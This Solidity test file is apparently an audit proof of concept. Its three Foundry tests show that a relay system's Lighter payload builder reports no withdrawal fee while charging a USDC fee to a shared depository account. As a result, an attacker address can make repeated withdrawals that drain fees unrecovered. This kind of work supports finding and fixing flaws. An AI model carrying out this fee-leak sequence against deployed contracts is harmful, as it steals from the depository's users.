// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {TestBase} from "./TestBase.sol";
import {Vm} from "./Vm.sol";
import {RelayHub} from "relay-chain/RelayHub.sol";
import {RelayAllocator, WithdrawRequest, WithdrawFee} from "relay-chain/RelayAllocator.sol";
import {Config} from "relay-chain/Config.sol";
import {LighterVmPayloadBuilder, LighterTransferRequest, LighterTransferInput} from "relay-chain/payload-builders/LighterVmPayloadBuilder.sol";

/// M1 finding G1: the Lighter builder never reports a `WithdrawFee`, while the payload it
/// produces charges `usdcFee` to the shared depository account. The allocator's fee path is
/// keyed on `withdrawFee.amount != 0`, so nothing is ever debited on the Hub to cover it.
contract PocLighterFee is TestBase {
    RelayHub internal hub;
    RelayAllocator internal allocator;
    Config internal config;
    LighterVmPayloadBuilder internal builder;

    bytes32 internal constant OPERATOR_ROLE = keccak256("OPERATOR_ROLE");

    string internal constant CHAIN = "lighter-x";
    uint64 internal constant FROM_ACCOUNT = 7;
    uint64 internal constant TO_ACCOUNT = 99;
    uint64 internal constant ASSET_INDEX = 3;
    uint64 internal constant MAX_FEE = 5_000_000; // 5 USDC, the configured ceiling
    uint256 internal constant WITHDRAW = 100e6;   // 100 USDC

    uint256 internal constant CURRENCY_WORD = 0x000000000000000000000000000000aa;
    address internal attacker = address(0xA11CE);
    address internal attackerAlias;

    function setUp() public {
        hub = new RelayHub(address(this));
        hub.grantRole(OPERATOR_ROLE, address(this));

        allocator = new RelayAllocator(address(this), address(hub), address(0xBEEF));
        // In deployment the allocator holds Hub OPERATOR_ROLE so it can burn on withdrawal.
        hub.grantRole(OPERATOR_ROLE, address(allocator));
        config = new Config(address(allocator));
        builder = new LighterVmPayloadBuilder(address(config));

        allocator.setPayloadBuilder(CHAIN, abi.encodePacked(FROM_ACCOUNT), address(builder));

        _set(builder.getFromAccountIndexKey(CHAIN), FROM_ACCOUNT);
        _set(builder.getLighterChainIdKey(CHAIN), 1);
        _set(builder.getFromRouteTypeKey(CHAIN, _currency()), 1);
        _set(builder.getToRouteTypeKey(CHAIN, _currency()), 1);
        _set(builder.getAssetIndexKey(CHAIN, _currency()), ASSET_INDEX);
        _set(builder.getMaxUsdcFeeKey(CHAIN), MAX_FEE);

        attackerAlias = address(uint160(uint256(keccak256(abi.encodePacked("relay", abi.encodePacked(attacker))))));
        hub.mint(attackerAlias, _tokenId(), WITHDRAW * 10);
    }

    function _currency() internal pure returns (bytes memory) {
        return abi.encodePacked(bytes16(uint128(CURRENCY_WORD)));
    }

    function _set(bytes32 key, uint64 value) internal {
        config.setConfigValue(key, bytes32(uint256(value)));
    }

    function _tokenId() internal pure returns (uint256) {
        return uint256(keccak256(abi.encodePacked(CHAIN, _currency())));
    }

    function _params(uint64 nonce, uint64 usdcFee) internal view returns (WithdrawRequest memory p) {
        p.chainId = CHAIN;
        p.depository = abi.encodePacked(FROM_ACCOUNT);
        p.currency = _currency();
        p.amount = WITHDRAW;
        p.spenderChainId = "relay";
        p.spender = abi.encodePacked(attacker);
        p.receiver = abi.encodePacked(TO_ACCOUNT);
        p.data = abi.encode(LighterTransferInput({nonce: nonce, apiKeyIndex: 2, usdcFee: usdcFee}));
        p.nonce = bytes32(uint256(nonce));
    }

    /// The builder reports zero additional debit while the payload charges MAX_FEE.
    function test_payloadCarriesFeeButBuilderReportsZero() public {
        WithdrawRequest memory p = _params(1, MAX_FEE);

        (bytes memory payload, WithdrawFee memory fee) = builder.buildPayload(CHAIN, p.depository, p);

        (, LighterTransferRequest memory req) = abi.decode(payload, (uint8, LighterTransferRequest));
        assertEq(req.usdcFee, MAX_FEE, "payload charges the depository account");
        assertEq(fee.amount, 0, "builder reports no Hub-side debit");
    }

    /// A withdrawal burns the principal and nothing else: the fee is never charged on the Hub.
    function test_withdrawalChargesNoFeeOnHub() public {
        uint256 before = hub.balanceOf(attackerAlias, _tokenId());

        vm.recordLogs();
        vm.prank(attacker);
        bytes32 requestHash = allocator.submitWithdrawRequest(_params(1, MAX_FEE));
        Vm.Log[] memory logs = vm.getRecordedLogs();

        require(allocator.payloads(requestHash).length > 0, "request recorded");

        assertEq(hub.balanceOf(attackerAlias, _tokenId()), before - WITHDRAW, "only the principal was burned");

        bytes32 feePaidTopic = keccak256("WithdrawFeePaid(bytes32,address,uint256,uint256)");
        uint256 feeEvents;
        for (uint256 i; i < logs.length; i++) {
            if (logs[i].topics[0] == feePaidTopic) feeEvents++;
        }
        assertEq(feeEvents, 0, "no WithdrawFeePaid emitted");
    }

    /// The outflow is repeatable: each round trip costs the depository account MAX_FEE and
    /// is charged to nobody on the Hub.
    function test_repeatableUnrecoveredOutflow() public {
        uint256 rounds = 3;
        uint256 cumulativeFee;

        for (uint64 i = 1; i <= rounds; i++) {
            uint256 aliasBefore = hub.balanceOf(attackerAlias, _tokenId());

            vm.prank(attacker);
            bytes32 h = allocator.submitWithdrawRequest(_params(i, MAX_FEE));

            bytes memory payload = allocator.payloads(h);
            (, LighterTransferRequest memory req) = abi.decode(payload, (uint8, LighterTransferRequest));
            cumulativeFee += req.usdcFee;

            assertEq(hub.balanceOf(attackerAlias, _tokenId()), aliasBefore - WITHDRAW, "principal burned each round");
        }

        assertEq(cumulativeFee, MAX_FEE * rounds, "three withdrawals carried three fees to the depository account");
        // Every fee above was paid by the Lighter depository account; the Hub debited nothing for it.
        assertEq(hub.balanceOf(attackerAlias, _tokenId()), WITHDRAW * 7, "attacker kept the rest of its principal");
    }
}
